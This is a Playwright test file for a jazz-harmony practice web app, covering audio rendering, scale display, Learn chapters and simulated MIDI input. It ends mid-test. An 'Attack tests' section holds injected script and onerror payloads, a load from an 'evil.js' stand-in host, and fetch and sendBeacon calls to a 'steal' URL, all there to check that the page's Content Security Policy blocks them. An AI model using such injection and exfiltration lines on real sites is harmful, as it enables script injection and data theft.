test('keys do not flash at all when motion is reduced', async () => {
  const { page } = await open();
  await page.emulateMedia({ reducedMotion: 'reduce' });
  await page.evaluate(() => {
    window.__flashes = 0;
    new MutationObserver((list) => { for (const m of list) if (m.target.classList?.contains('is-sounding')) window.__flashes += 1; })
      .observe(document.getElementById('keyboard'), { subtree: true, attributes: true, attributeFilter: ['class'] });
  });
  await page.click('#play-scale');
  await playing(page);
  await page.waitForTimeout(900);
  await page.click('#stop');
  assert.equal(await page.evaluate(() => window.__flashes), 0);
  await page.close();
});

test('the Gravity picker shows a tonic spelled outside the twelve roots', async () => {
  const { page } = await open();
  await enterChord(page, 'Gb7');
  await page.click('#tab-gravity');
  assert.equal(await page.$eval('#gravity-tonic', (el) => el.selectedOptions[0].textContent), 'F♭');
  await page.close();
});

test('a ringing chord sounds until stopAll, then falls silent (real audio graph)', async () => {
  const { page } = await open();
  const energy = await page.evaluate(async () => {
    const { createEngine } = await import('/js/audio/engine.js');
    class Offline extends OfflineAudioContext {
      constructor() { super(1, 44100, 44100); }
      get state() { return 'running'; }
    }
    const engine = createEngine({ AudioContextCtor: Offline, volume: 1 });
    await engine.resume();
    const ctx = engine.context();
    engine.note(48, 0, 4, { gain: 0.12 });
    engine.note(55, 0, 4, { gain: 0.12 });
    ctx.suspend(0.5).then(() => { engine.stopAll(); ctx.resume(); });
    const data = (await ctx.startRendering()).getChannelData(0);
    const rms = (a, b) => Math.sqrt(data.slice(a * 44100, b * 44100).reduce((s, v) => s + v * v, 0) / ((b - a) * 44100));
    return { during: rms(0.1, 0.4), after: rms(0.8, 1) };
  });
  assert.ok(energy.during > 0.01, JSON.stringify(energy));
  assert.ok(energy.after < 0.0005, JSON.stringify(energy));
  await page.close();
});

test('if the piano cannot load, a note sounds like a struck electric-piano key: bright attack that mellows and fades', async () => {
  const { page } = await open();
  const shape = await page.evaluate(async () => {
    const { createEngine } = await import('/js/audio/engine.js');
    class Offline extends OfflineAudioContext {
      constructor() { super(1, 44100, 44100); }
      get state() { return 'running'; }
    }
    const engine = createEngine({ AudioContextCtor: Offline, volume: 1, loadSamples: async () => { throw new Error('offline'); } });
    await engine.resume();
    if (engine.sound() !== 'electric') throw new Error(engine.sound());
    engine.note(57, 0, 1);
    const x = (await engine.context().startRendering()).getChannelData(0);
    const win = (a, b) => x.subarray(Math.round(a * 44100), Math.round(b * 44100));
    const rms = (a, b) => { const w = win(a, b); return Math.sqrt(w.reduce((s, v) => s + v * v, 0) / w.length); };
    // Brightness: energy of the sample-to-sample change relative to the signal's energy.
    const bright = (a, b) => { const w = win(a, b); let d = 0, e = 0; for (let i = 1; i < w.length; i++) { d += (w[i] - w[i - 1]) ** 2; e += w[i] ** 2; } return d / e; };
    return { early: rms(0.01, 0.06), late: rms(0.5, 0.6), brightEarly: bright(0.01, 0.06), brightLate: bright(0.5, 0.6) };
  });
  assert.ok(shape.early > 0.02, JSON.stringify(shape));
  assert.ok(shape.brightEarly > shape.brightLate * 1.5, `attack should be brighter than the ring: ${JSON.stringify(shape)}`);
  assert.ok(shape.late < shape.early, `should fade: ${JSON.stringify(shape)}`);
  assert.ok(shape.late > shape.early * 0.05, `should still ring: ${JSON.stringify(shape)}`);
  await page.close();
});

test('the chord table scrolls from the keyboard at phone width, so the Note column is reachable', async () => {
  const page = await browser.newPage({ viewport: { width: 320, height: 800 } });
  await page.goto(server.url + '/#reference');
  const scroller = page.locator('.table-scroll');
  assert.equal(await scroller.getAttribute('tabindex'), '0');
  assert.equal(await scroller.getAttribute('role'), 'region');
  assert.equal(await scroller.getAttribute('aria-labelledby'), 'h-chords');
  await scroller.focus();
  for (let i = 0; i < 5; i++) await page.keyboard.press('ArrowRight');
  // Newer Chromium scrolls smoothly from the keyboard, so wait for the scroll to land.
  await page.waitForFunction(() => document.querySelector('.table-scroll').scrollLeft > 0, null, { timeout: 3000 });
  await page.close();
});

test('organ and pad drones hold steadily, then fall silent when released (real audio graph)', async () => {
  const { page } = await open();
  const result = await page.evaluate(async () => {
    const { createEngine } = await import('/js/audio/engine.js');
    async function render(instrument) {
      class Offline extends OfflineAudioContext {
        constructor() { super(1, 44100 * 4, 44100); }
        get state() { return 'running'; }
      }
      const engine = createEngine({ AudioContextCtor: Offline, volume: 1, loadSamples: async () => new Map() });
      await engine.resume();
      const ctx = engine.context();
      engine.hold([48, 55], 0, { gain: 0.12, instrument });
      ctx.suspend(3).then(() => { engine.stopAll(0.1); ctx.resume(); });
      const x = (await ctx.startRendering()).getChannelData(0);
      const rms = (a, b) => { const w = x.subarray(a * 44100, b * 44100); return Math.sqrt(w.reduce((s, v) => s + v * v, 0) / w.length); };
      return { early: rms(instrument === 'pad' ? 1.6 : 0.2, instrument === 'pad' ? 2.0 : 0.6), late: rms(2.5, 2.9), after: rms(3.3, 3.5) };
    }
    return { organ: await render('organ'), pad: await render('pad') };
  });
  for (const [name, r] of Object.entries(result)) {
    assert.ok(r.early > 0.01, `${name} sounds: ${JSON.stringify(r)}`);
    assert.ok(r.late > r.early * 0.5, `${name} holds: ${JSON.stringify(r)}`);
    assert.ok(r.after < 0.002, `${name} stops: ${JSON.stringify(r)}`);
  }
  await page.close();
});

test('a pad note shorter than its swell still sounds (it swells faster to fit)', async () => {
  const { page } = await open();
  const r = await page.evaluate(async () => {
    const { createEngine } = await import('/js/audio/engine.js');
    class Offline extends OfflineAudioContext {
      constructor() { super(1, 44100 * 3, 44100); }
      get state() { return 'running'; }
    }
    const e = createEngine({ AudioContextCtor: Offline, volume: 0.7 });
    await e.resume();
    e.note(48, 0, 1, { gain: 0.12, instrument: 'pad' });
    const x = (await e.context().startRendering()).getChannelData(0);
    const rms = (a, b) => { const w = x.subarray(a * 44100, b * 44100); return Math.sqrt(w.reduce((s, v) => s + v * v, 0) / w.length); };
    return { during: rms(0.3, 0.9), after: rms(2.5, 2.9) };
  });
  assert.ok(r.during > 0.005, `a one-second pad note is heard: ${JSON.stringify(r)}`);
  assert.ok(r.after < r.during / 20, `and lets go: ${JSON.stringify(r)}`);
  await page.close();
});

test('if the bass cannot load during a lead, each chord’s drone is the organ’s root and fifth', async () => {
  const { page } = await open();
  await page.route('**/audio/bass/**', (route) => route.fulfill({ status: 404, body: '' }));
  await page.selectOption('#drone-sound', 'bass');
  await page.check('#hold-tonic'); // off by default since 2026-12-04
  await nextChord(page, 'Dm7');
  await lead(page, 'Smooth').locator('button').click();
  await playing(page);
  await page.waitForFunction(async () => (await import('/js/main.js')).app.transport.current()?.droneSound === 'organ');
  const p = await page.evaluate(async () => { const c = (await import('/js/main.js')).app.transport.current(); return { drones: c.stepDrones, drone: c.drone ?? null }; });
  assert.deepEqual(p.drones.map((d) => d.length), [2, 2], JSON.stringify(p));
  assert.ok(p.drones.every((d) => d[0] >= 48), `organ drones sit in octave 3, not the bass's octave 2: ${JSON.stringify(p)}`);
  assert.equal(p.drone, null, 'a lead carries its drones per chord');
  await page.click('#stop');
  await page.close();
});

test('the upright bass plays its recordings from this site: plucked, then gone', async () => {
  const { page, problems } = await open();
  const shape = await page.evaluate(async () => {
    const { createEngine } = await import('/js/audio/engine.js');
    class Offline extends OfflineAudioContext {
      constructor() { super(1, 44100 * 3, 44100); }
      get state() { return 'running'; }
    }
    const engine = createEngine({ AudioContextCtor: Offline, volume: 1 });
    await engine.resume();
    const ready = await engine.ensure('bass');
    engine.note(36, 0, 1.5, { gain: 0.12, instrument: 'bass' });
    const x = (await engine.context().startRendering()).getChannelData(0);
    const rms = (a, b) => { const w = x.subarray(a * 44100, b * 44100); return Math.sqrt(w.reduce((s, v) => s + v * v, 0) / w.length); };
    return { ready, early: rms(0.02, 0.3), after: rms(2.4, 2.8) };
  });
  assert.equal(shape.ready, 'ready');
  assert.ok(shape.early > 0.005, JSON.stringify(shape));
  assert.ok(shape.after < 0.001, JSON.stringify(shape));
  assert.deepEqual(problems, []);
  await page.close();
});

test('the drone sounds sit at a similar loudness: pad, piano and each bass note within 6 dB of the organ', async () => {
  const { page } = await open();
  const db = await page.evaluate(async () => {
    const { createEngine } = await import('/js/audio/engine.js');
    const { INSTRUMENTS } = await import('/js/audio/instruments.js');
    // Each at its drone gain. Held sounds are measured once they've swelled in (the pad takes 1.5 s).
    async function level(instrument, midis, from = 0, to = 0.5) {
      class Offline extends OfflineAudioContext {
        constructor() { super(1, 44100 * 3, 44100); }
        get state() { return 'running'; }
      }
      const e = createEngine({ AudioContextCtor: Offline, volume: 0.7 });
      await e.resume();
      await e.ensure(instrument);
      const gain = 0.12 * INSTRUMENTS[instrument].droneLevel;
      if (instrument === 'organ' || instrument === 'pad') e.hold(midis, 0, { gain, instrument });
      else midis.forEach((m) => e.note(m, 0, 0.9, { gain, instrument }));
      const w = (await e.context().startRendering()).getChannelData(0).subarray(from * 44100, to * 44100);
      return 20 * Math.log10(Math.sqrt(w.reduce((s, v) => s + v * v, 0) / w.length));
    }
    const out = { organ: await level('organ', [48, 55]), pad: await level('pad', [48, 55], 1.8, 2.3), piano: await level('piano', [48, 55]) };
    for (const m of [36, 38, 40, 42, 45, 47]) out[`bass${m}`] = await level('bass', [m]);
    return out;
  });
  for (const [k, v] of Object.entries(db)) {
    if (k !== 'organ') assert.ok(Math.abs(v - db.organ) <= 6, `${k} ${v.toFixed(1)} dB vs organ ${db.organ.toFixed(1)} dB: ${JSON.stringify(db)}`);
  }
  await page.close();
});

test('a note plays the recorded piano from this site: it strikes, rings and dies away', async () => {
  const { page, problems } = await open();
  const shape = await page.evaluate(async () => {
    const { createEngine } = await import('/js/audio/engine.js');
    class Offline extends OfflineAudioContext {
      constructor() { super(1, 44100 * 3, 44100); }
      get state() { return 'running'; }
    }
    const engine = createEngine({ AudioContextCtor: Offline, volume: 1 });
    await engine.resume();
    engine.note(62, 0, 2.5); // D4: retuned from the D♯4 recording
    const x = (await engine.context().startRendering()).getChannelData(0);
    const rms = (a, b) => { const w = x.subarray(a * 44100, b * 44100); return Math.sqrt(w.reduce((s, v) => s + v * v, 0) / w.length); };
    return { sound: engine.sound(), early: rms(0.02, 0.2), late: rms(2, 2.4), after: rms(2.8, 3) };
  });
  assert.equal(shape.sound, 'piano');
  assert.ok(shape.early > 0.02, JSON.stringify(shape));
  assert.ok(shape.late < shape.early * 0.5, `should die away: ${JSON.stringify(shape)}`);
  assert.ok(shape.after < 0.002, `silent after the key is let go: ${JSON.stringify(shape)}`);
  assert.deepEqual(problems, []);
  await page.close();
});

test('Stop after defaults to 2 bars, is shared with Gravity, and is remembered', async () => {
  const { page } = await open();
  assert.equal(await page.inputValue('#stop-after'), '2');
  const labels = await page.$$eval('#stop-after option', (os) => os.map((o) => o.textContent));
  assert.deepEqual(labels, ['2 bars', '4 bars', '6 bars', '8 bars', 'Until I press Stop']);
  await page.selectOption('#stop-after', '4');
  assert.equal(await page.inputValue('#gravity-stop-after'), '4');
  await page.reload();
  await page.waitForFunction(() => document.getElementById('tonic')?.textContent.length > 0);
  assert.equal(await page.inputValue('#stop-after'), '4');
  await page.goto(server.url + '/#gravity');
  await page.selectOption('#gravity-stop-after', '0');
  assert.equal(await page.inputValue('#stop-after'), '0');
  await page.close();
});

test('pressing Drone loads the piano and plays it under the CSP', async () => {
  const { page, problems } = await open();
  const audio = [];
  page.on('request', (r) => { if (r.url().includes('/audio/piano/')) audio.push(r.url()); });
  await page.click('#drone');
  await page.waitForFunction(() => /^Playing/.test(document.getElementById('now-playing').textContent));
  assert.equal(audio.length, 25);
  assert.ok(audio.every((u) => u.startsWith(server.url)));
  assert.deepEqual(problems, []);
  await page.click('#stop');
  await page.close();
});

test('clicking a scale card selects it without playing', async () => {
  const { page } = await open();
  await page.locator('.ladder-card').nth(1).click();
  assert.equal(await page.getAttribute('.ladder-card >> nth=1', 'aria-pressed'), 'true');
  assert.match(await page.textContent('#selected-scale'), /Lydian Augmented/);
  assert.equal(await page.getAttribute('#play-scale', 'aria-pressed'), 'false');
  assert.match(await page.textContent('#now-playing'), /Silent/);
  await page.click('#play-scale');
  await playing(page);
  assert.match(await page.textContent('#now-playing'), /Lydian Augmented/);
  await page.click('#stop');
  await page.close();
});

test('scale cards show the notes from the chord root, with the familiar mode name', async () => {
  const { page } = await open();
  await enterChord(page, 'Cm7');
  const first = page.locator('.ladder-card').first();
  assert.equal(await first.locator('.ladder-mode').textContent(), 'C Dorian');
  assert.match(await first.textContent(), /From C: C D E♭ F G A B♭(?! ·)/);
  await page.selectOption('#start-on', 'root');
  await page.click('#play-scale');
  await playing(page);
  assert.match(await page.textContent('#now-playing'), /E♭ Lydian from C \(C Dorian\)/);
  await page.click('#stop');
  await page.close();
});

test('each scale row leads with its mode name and has its own Play', async () => {
  const { page } = await open();
  await enterChord(page, 'Cm7');
  const first = page.locator('#ladder > li.ladder-row').first();
  assert.equal(await first.locator('.ladder-card > span').first().getAttribute('class'), 'ladder-mode');
  assert.equal(await first.locator('.ladder-mode').textContent(), 'C Dorian');
  assert.equal(await page.getAttribute('#ladder-play-0', 'aria-label'), 'Play C Dorian');
  const rows = await page.locator('#ladder > li').count();
  assert.ok(rows > 1);
  for (let i = 0; i < rows; i++) {
    const row = page.locator('#ladder > li').nth(i);
    assert.equal(await row.locator('button.ladder-play').count(), 1, `row ${i} has one Play`);
    const box = await row.locator('button.ladder-play').boundingBox();
    assert.ok(box.height >= 24 && box.width >= 24, `row ${i} Play is at least 24 px`);
  }
  await page.close();
});

test('a row says its scale name once when the mode name is the same', async () => {
  const { page } = await open();
  await enterChord(page, 'Dm7');
  const rows = await page.locator('#ladder > li').count();
  for (let i = 0; i < rows; i++) {
    const row = page.locator('#ladder > li').nth(i);
    const same = (await row.locator('.ladder-mode').textContent()) === (await row.locator('.ladder-name').textContent());
    assert.equal(await row.locator('.ladder-name').isVisible(), !same, `row ${i}`);
  }
  await page.close();
});

test("a row's Play picks that scale and plays it", async () => {
  const { page } = await open();
  await enterChord(page, 'Cm7');
  const name = await page.locator('.ladder-name').nth(1).textContent();
  await page.click('#ladder-play-1');
  assert.equal(await page.getAttribute('.ladder-card >> nth=1', 'aria-pressed'), 'true');
  await playing(page);
  assert.ok((await page.textContent('#now-playing')).includes(name), 'now playing names the second scale');
  await page.click('#stop');
  await page.close();
});

test("when the chord root isn't in a scale, the row leads with the Lydian scale name", async () => {
  const { page } = await open();
  for (const [chord, root] of [['Cmaj7', 'C'], ['Cm7', 'C'], ['G7', 'G'], ['Bm7b5', 'B']]) {
    await enterChord(page, chord);
    const rows = await page.locator('#ladder > li').count();
    for (let i = 0; i < rows; i++) {
      const row = page.locator('#ladder > li').nth(i);
      const lead = await row.locator('.ladder-mode').textContent();
      if ((await row.locator('.ladder-from').textContent()).includes("isn't in this scale")) {
        assert.equal(lead, await row.locator('.ladder-name').textContent(), `${chord} row ${i}`);
      } else {
        // The root is in the scale: lead with its mode, or with the scale's own name when that mode has none.
        assert.ok(lead.startsWith(root + ' ') || lead === await row.locator('.ladder-name').textContent(), `${chord} row ${i} leads with ${root}: ${lead}`);
      }
      assert.equal(await row.locator('button.ladder-play').getAttribute('aria-label'), 'Play ' + lead);
    }
  }
  await page.close();
});

test('the staff line sits inside its row card', async () => {
  const { page } = await open();
  await page.click('#show-notation');
  const line = page.locator('#ladder li svg.staff-line-view').first();
  assert.equal(await line.evaluate((el) => el.closest('li')?.classList.contains('ladder-row')), true);
  const [a, b] = [await line.boundingBox(), await page.locator('#ladder > li').first().boundingBox()];
  assert.ok(a.x >= b.x - 1 && a.y >= b.y - 1 && a.x + a.width <= b.x + b.width + 1 && a.y + a.height <= b.y + b.height + 1, 'inside the row');
  await page.close();
});

test('the drone plays the bass note by default, and the picker changes it', async () => {
  const { page } = await open();
  assert.equal(await page.inputValue('#drone-on'), 'bass');
  await enterChord(page, 'Cmaj7/E');
  await page.click('#drone');
  await playing(page);
  assert.match(await page.textContent('#now-playing'), /Drone on E\b/);
  await page.selectOption('#drone-on', 'tonic');
  await enterChord(page, 'Cm7');
  await page.click('#drone');
  await page.waitForFunction(() => /Drone on E♭/.test(document.getElementById('now-playing').textContent));
  assert.equal(await page.isVisible('#drone-other'), false);
  await page.selectOption('#drone-on', 'other');
  assert.equal(await page.isVisible('#drone-other'), true);
  await page.click('#stop');
  await page.close();
});

test('changing the chord type keeps the slash bass', async () => {
  const { page } = await open();
  await enterChord(page, 'Cmaj7/E');
  await page.selectOption('#chord-quality', 'm7');
  assert.equal(await page.inputValue('#chord-text'), 'Cm7/E');
  await enterChord(page, 'G7');
  await page.selectOption('#chord-quality', 'maj7');
  assert.equal(await page.inputValue('#chord-text'), 'Gmaj7');
  await page.close();
});

test('Learn: chapters of sections, each example plays and shows where it is', async () => {
  const { page, problems } = await open('/#learn');
  assert.equal(await page.locator('#view-learn .learn-section').count(), 21);
  assert.equal(await page.locator('#view-learn .learn-section > h3').count(), 21);
  const section = page.locator('#learn-horizontal');
  await section.locator('.learn-play').first().click();
  await page.waitForFunction(() => /D–7/.test(document.querySelector('#learn-horizontal .learn-now').textContent));
  await page.waitForFunction(() => document.querySelectorAll('#learn-horizontal [aria-current="true"]').length === 1);
  await section.locator('.learn-stop').first().click();
  await page.waitForFunction(() => document.getElementById('live').textContent === 'Stopped');
  assert.equal(await page.locator('#learn-horizontal [aria-current="true"]').count(), 0);
  assert.deepEqual(problems, []);
  await page.close();
});

test('Learn: an example replaces whatever Practice was playing', async () => {
  const { page } = await open();
  await page.click('#play-scale');
  await page.click('#tab-learn');
  await page.locator('#learn-vertical .learn-play').click();
  await page.waitForFunction(() => /C–7/.test(document.querySelector('#learn-vertical .learn-now').textContent));
  await page.click('#tab-practice');
  assert.equal(await page.getAttribute('#play-scale', 'aria-pressed'), 'false');
  await page.click('#stop');
  await page.close();
});

test('Learn: the first chord is highlighted as soon as an example starts', async () => {
  const { page } = await open('/#learn');
  await page.locator('#learn-home-away .learn-play').click();
  await playing(page); // the piano loads on the first press; then the highlight must be immediate
  await page.waitForFunction(() => document.querySelector('#learn-home-away .learn-chords li')?.getAttribute('aria-current') === 'true', null, { timeout: 1500 });
  await page.locator('#learn-home-away .learn-stop').click();
  await page.close();
});

test('Learn: changing the Practice chord does not replace a playing example', async () => {
  const { page } = await open('/#learn');
  await page.locator('#learn-horizontal .learn-play').first().click();
  await playing(page);
  await page.click('#tab-practice');
  await enterChord(page, 'G7');
  await page.waitForTimeout(300);
  assert.match(await page.textContent('#now-playing'), /ii–V–I/);
  await page.click('#stop');
  await page.close();
});

test('Practice says when the bass is outside the parent scale', async () => {
  const { page } = await open();
  await enterChord(page, 'D/C');
  assert.match(await page.textContent('#bass-note'), /bass C isn't in D Lydian/);
  await enterChord(page, 'Cmaj7/E');
  assert.equal((await page.textContent('#bass-note')).trim(), '');
  await page.close();
});

test('Learn: the tradition label follows the heading', async () => {
  const { page } = await open('/#learn');
  const order = await page.evaluate(() => [...document.querySelector('#learn-home-away').children].slice(0, 2).map((e) => e.tagName));
  assert.deepEqual(order, ['H3', 'P']);
  await page.close();
});

test('Learn: a contents list links to each chapter that has content, in order', async () => {
  const { page } = await open('/#learn');
  const links = page.locator('nav.learn-contents a');
  assert.deepEqual(await links.allTextContents(), ['What it is', 'The theory', 'Why use it', 'Exercises', 'Tension and release', 'Voice leading', 'Hip voicings']);
  const chapters = await page.$$eval('#view-learn .learn-chapter', (els) => els.map((e) => e.id));
  assert.deepEqual(chapters, ['learn-concept', 'learn-theory', 'learn-purpose', 'learn-exercises', 'learn-tension', 'learn-voice-leading', 'learn-hip']);
  assert.deepEqual(await page.$$eval('#view-learn .learn-chapter > h2', (els) => els.map((e) => e.textContent)),
    ['What it is', 'The theory', 'Why use it', 'Exercises', 'Tension and release', 'Voice leading', 'Hip voicings']);
  for (const [i, id] of chapters.entries()) {
    await links.nth(i).focus();
    await page.keyboard.press('Enter');
    await page.waitForFunction((cid) => document.activeElement?.closest('.learn-chapter')?.id === cid
      && document.activeElement.tagName === 'H2', id);
    assert.equal(await page.evaluate(() => location.hash), '#learn', 'the view stays on Learn');
    assert.equal(await page.isVisible('#view-learn'), true);
  }
  await page.close();
});

// ---------- MIDI (simulated keyboard) ----------

// Runs inside the page: Playwright passes only the function's text, so
// options arrive as its argument (initArg), not from the test's scope.
const fakeMidi = ({ reject = false } = {}) => {
  window.__midiRequested = false;
  const input = { name: 'Test Keys', onmidimessage: null };
  const access = { inputs: new Map([['k', input]]), onstatechange: null };
  navigator.requestMIDIAccess = async (opts) => {
    window.__midiRequested = true;
    window.__midiOpts = opts;
    if (reject) throw new DOMException('denied', 'NotAllowedError');
    return access;
  };
  const send = (data) => input.onmidimessage?.({ data: Uint8Array.from(data) });
  let down = [];
  window.__midi = {
    play(notes) { down.forEach((n) => send([0x80, n, 0])); down = notes; notes.forEach((n) => send([0x90, n, 100])); },
    release() { down.forEach((n) => send([0x80, n, 0])); down = []; },
  };
};

test('MIDI: nothing is requested until Connect is pressed', async () => {
  const { page } = await open('/', { init: fakeMidi });
  await page.waitForTimeout(300);
  assert.equal(await page.evaluate(() => window.__midiRequested), false);
  assert.match(await page.textContent('#midi-status'), /MIDI is off/);
  await page.close();
});

test('MIDI: hold a chord on the keyboard and it becomes the chord', async () => {
  const { page, problems } = await open('/', { init: fakeMidi });
  await page.click('#midi-connect');
  await page.waitForFunction(() => /Listening to Test Keys/.test(document.getElementById('midi-status').textContent));
  assert.deepEqual(await page.evaluate(() => window.__midiOpts), { sysex: false });
  assert.equal(await page.getAttribute('#midi-connect', 'aria-pressed'), 'true');
  await page.evaluate(() => window.__midi.play([62, 65, 69, 72]));
  await page.waitForFunction(() => document.getElementById('chord-text').value === 'Dm7');
  assert.match(await page.textContent('#tonic'), /F/);
  assert.match(await page.textContent('#midi-heard'), /D–7/);
  await page.evaluate(() => window.__midi.release());
  await page.waitForTimeout(300);
  assert.equal(await page.inputValue('#chord-text'), 'Dm7');
  await page.evaluate(() => window.__midi.play([60, 62, 64, 65]));
  await page.waitForFunction(() => /isn't a chord I know yet/.test(document.getElementById('midi-heard').textContent));
  assert.equal(await page.inputValue('#chord-text'), 'Dm7');
  await page.click('#midi-disconnect');
  assert.match(await page.textContent('#midi-status'), /MIDI is off/);
  assert.equal(await page.getAttribute('#midi-connect', 'aria-pressed'), 'false');
  assert.deepEqual(problems, []);
  await page.close();
});

test('MIDI: striking the same chord again does not restart or re-announce', async () => {
  const { page } = await open('/', { init: fakeMidi });
  await page.click('#midi-connect');
  await page.waitForFunction(() => /Listening/.test(document.getElementById('midi-status').textContent));
  await page.evaluate(() => window.__midi.play([62, 65, 69, 72]));
  await page.waitForFunction(() => /Lydian tonic F/.test(document.getElementById('live').textContent));
  await page.evaluate(() => {
    window.__liveChanges = 0;
    new MutationObserver(() => { window.__liveChanges += 1; }).observe(document.getElementById('live'), { childList: true, characterData: true, subtree: true });
  });
  await page.evaluate(() => { window.__midi.release(); window.__midi.play([62, 65, 69, 72]); });
  await page.waitForTimeout(600);
  assert.equal(await page.evaluate(() => window.__liveChanges), 0);
  await page.close();
});

test('MIDI: one clear announcement per chord, and the heard line is not a second live region', async () => {
  const { page } = await open('/', { init: fakeMidi });
  assert.equal(await page.getAttribute('#midi-heard', 'aria-live'), null);
  await page.click('#midi-connect');
  await page.waitForFunction(() => /Listening/.test(document.getElementById('midi-status').textContent));
  await page.click('#play-scale');
  await playing(page);
  await page.evaluate(() => window.__midi.play([55, 59, 62, 65]));
  await page.waitForFunction(() => /G 7: Lydian tonic F/.test(document.getElementById('live').textContent));
  assert.match(await page.textContent('#live'), /Playing F Lydian/);
  await page.evaluate(() => window.__midi.play([60, 62, 64, 65]));
  await page.waitForFunction(() => /isn't a chord I know yet/.test(document.getElementById('live').textContent));
  await page.click('#stop');
  await page.close();
});

test('MIDI: the button label stays fixed; its pressed state tells the story', async () => {
  const { page } = await open('/', { init: fakeMidi });
  await page.click('#midi-connect');
  await page.waitForFunction(() => /Listening/.test(document.getElementById('midi-status').textContent));
  assert.match(await page.textContent('#midi-connect'), /Connect MIDI keyboard/);
  assert.equal(await page.getAttribute('#midi-connect', 'aria-describedby'), null);
  await page.close();
});

test('MIDI: the Connect button is a true toggle', async () => {
  const { page } = await open('/', { init: fakeMidi });
  await page.click('#midi-connect');
  await page.waitForFunction(() => /Listening/.test(document.getElementById('midi-status').textContent));
  await page.click('#midi-connect');
  assert.match(await page.textContent('#midi-status'), /MIDI is off/);
  assert.equal(await page.getAttribute('#midi-connect', 'aria-pressed'), 'false');
  await page.close();
});

test('MIDI: a browser without Web MIDI gets a helpful note', async () => {
  const { page } = await open('/', { init: () => { delete Navigator.prototype.requestMIDIAccess; delete navigator.requestMIDIAccess; } });
  await page.click('#midi-connect');
  await page.waitForFunction(() => /isn't available in this browser/.test(document.getElementById('midi-status').textContent));
  await page.close();
});

test('MIDI: a declined permission is explained', async () => {
  const { page } = await open('/', { init: fakeMidi, initArg: { reject: true } });
  await page.click('#midi-connect');
  await page.waitForFunction(() => /Permission was declined/.test(document.getElementById('midi-status').textContent));
  await page.close();
});

// ---------- Attack tests: the policy must stop these ----------

test('injected inline scripts and handlers do not run', async () => {
  const { page, problems } = await open();
  await page.evaluate(() => {
    const s = document.createElement('script');
    s.textContent = 'window.__x = 1';
    document.body.append(s);
    const img = document.createElement('img');
    img.setAttribute('src', 'data:,x');
    img.setAttribute('onerror', 'window.__y = 1');
    document.body.append(img);
    const div = document.createElement('div');
    div.innerHTML = '<img src="nope.png" onerror="window.__z = 1">';
    document.body.append(div);
  });
  await page.waitForTimeout(300);
  assert.equal(await page.evaluate(() => window.__x), undefined);
  assert.equal(await page.evaluate(() => window.__y), undefined);
  assert.equal(await page.evaluate(() => window.__z), undefined);
  assert.ok(problems.some((p) => /Content Security Policy/.test(p)));
  await page.close();
});

test('scripts from other sites are refused', async () => {
  const { page } = await open();
  const loaded = await page.evaluate(() => new Promise((resolve) => {
    const s = document.createElement('script');
    s.src = 'https://example.com/evil.js';
    s.onload = () => resolve(true);
    s.onerror = () => resolve(false);
    document.head.append(s);
  }));
  assert.equal(loaded, false);
  await page.close();
});

test('the page cannot send data anywhere', async () => {
  const { page, problems } = await open();
  const outbound = [];
  page.on('request', (r) => { if (!r.url().startsWith(server.url)) outbound.push(r.url()); });
  const outcome = await page.evaluate(async () => {
    try { await fetch('https://example.com/steal?x=1'); return 'sent'; } catch { return 'blocked'; }
  });
  assert.equal(outcome, 'blocked');
  // sendBeacon reports true when it queues; what matters is that nothing leaves.
  await page.evaluate(() => { try { navigator.sendBeacon('https://example.com/b', 'x'); } catch {} });
  await page.waitForTimeout(400);
  assert.deepEqual(outbound.filter((u) => !u.startsWith('data:')), []);
  assert.ok(problems.some((p) => /connect-src/.test(p)));
  await page.close();
});

test('another site cannot frame the app', async () => {
  const { createServer } = await import('node:http');
  const evil = createServer((req, res) => {
    res.writeHead(200, { 'Content-Type': 'text/html' });
    res.end(`<!doctype html><iframe id="f" src="${server.url}/"></iframe>`);
  });
  await new Promise((r) => evil.listen(0, '127.0.0.1', r));
  const page = await browser.newPage();
  try {
    await page.goto(`http://localhost:${evil.address().port}/`);
    await page.waitForTimeout(800);
    const frame = page.frames().find((f) => f !== page.mainFrame());
    const inside = frame ? await frame.$('#tonic').catch(() => null) : null;
    assert.equal(inside, null);
  } finally {
    await page.close();
    await new Promise((r) => evil.close(r));
  }
});

// ---------- Learn: progressions on the grand staff ----------

test('Learn: notation starts on, an example shows its chords in order on one grand staff', async () => {
  const { page, problems } = await open('/#learn');
  const box = page.locator('#learn-ingoing-outgoing .learn-staff');
  assert.equal(await page.getAttribute('#learn-notation', 'aria-pressed'), 'true', 'notation starts on in Learn');
  assert.equal(await box.isVisible(), true);
  assert.equal(await box.locator('svg.staff').count(), 1);
  const chords = (await page.locator('#learn-ingoing-outgoing .learn-chords li').allTextContents()).map((t) => t.split(' · ')[0]);
  assert.deepEqual(await box.locator('.staff-symbol').allTextContents(), chords);
  const label = await box.locator('svg.staff').getAttribute('aria-label');
  let at = -1;
  for (const name of ['C major 7', 'C major 7, sharp 5', 'C 7, sharp 11', 'C major 7']) {
    const next = label.indexOf(name, at + 1);
    assert.ok(next > at, `${name} after position ${at} in: ${label}`);
    at = next;
  }
  // Learn and Practice keep separate settings: Practice still starts off.
  assert.equal(await page.getAttribute('#show-notation', 'aria-pressed'), 'false');
  await page.click('#learn-notation');
  assert.equal(await page.getAttribute('#learn-notation', 'aria-pressed'), 'false');
  assert.equal(await box.isVisible(), false);
  assert.equal(await page.getAttribute('#show-notation', 'aria-pressed'), 'false');
  // Turning it off is remembered.
  await page.reload();
  await page.waitForSelector('#learn-notation');
  assert.equal(await page.getAttribute('#learn-notation', 'aria-pressed'), 'false');
  assert.equal(await box.isVisible(), false);
  assert.deepEqual(problems, []);
  await page.close();
});

test('Learn: voice-leading examples always show the grand staff', async () => {
  const { page } = await open('/#learn');
  await page.click('#learn-notation');
  assert.equal(await page.getAttribute('#learn-notation', 'aria-pressed'), 'false');
  assert.equal(await page.isVisible('#learn-voice-leading-bass .learn-staff svg.staff'), true);
  await page.close();
});

test('Learn: at 320 px the staves scroll inside their own box, never the page', async () => {
  const page = await browser.newPage({ viewport: { width: 320, height: 800 } });
  await page.goto(server.url + '/#learn');
  await page.waitForSelector('#learn-notation');
  assert.ok(await page.evaluate(() => document.documentElement.scrollWidth <= 320), 'no sideways page scroll');
  const box = page.locator('#learn-voice-leading-bass .learn-staff');
  assert.ok(await box.evaluate((b) => b.scrollWidth > b.clientWidth), 'the long example scrolls inside its box');
  assert.equal(await box.getAttribute('tabindex'), '0');
  assert.match(await box.getAttribute('aria-label'), /notation/i);
  await page.close();
});

test('Learn: pressing one example, then another, leaves only the second marked as playing', async () => {
  const { page } = await open('/#learn');
  await page.locator('#learn-home-away .learn-play').click();
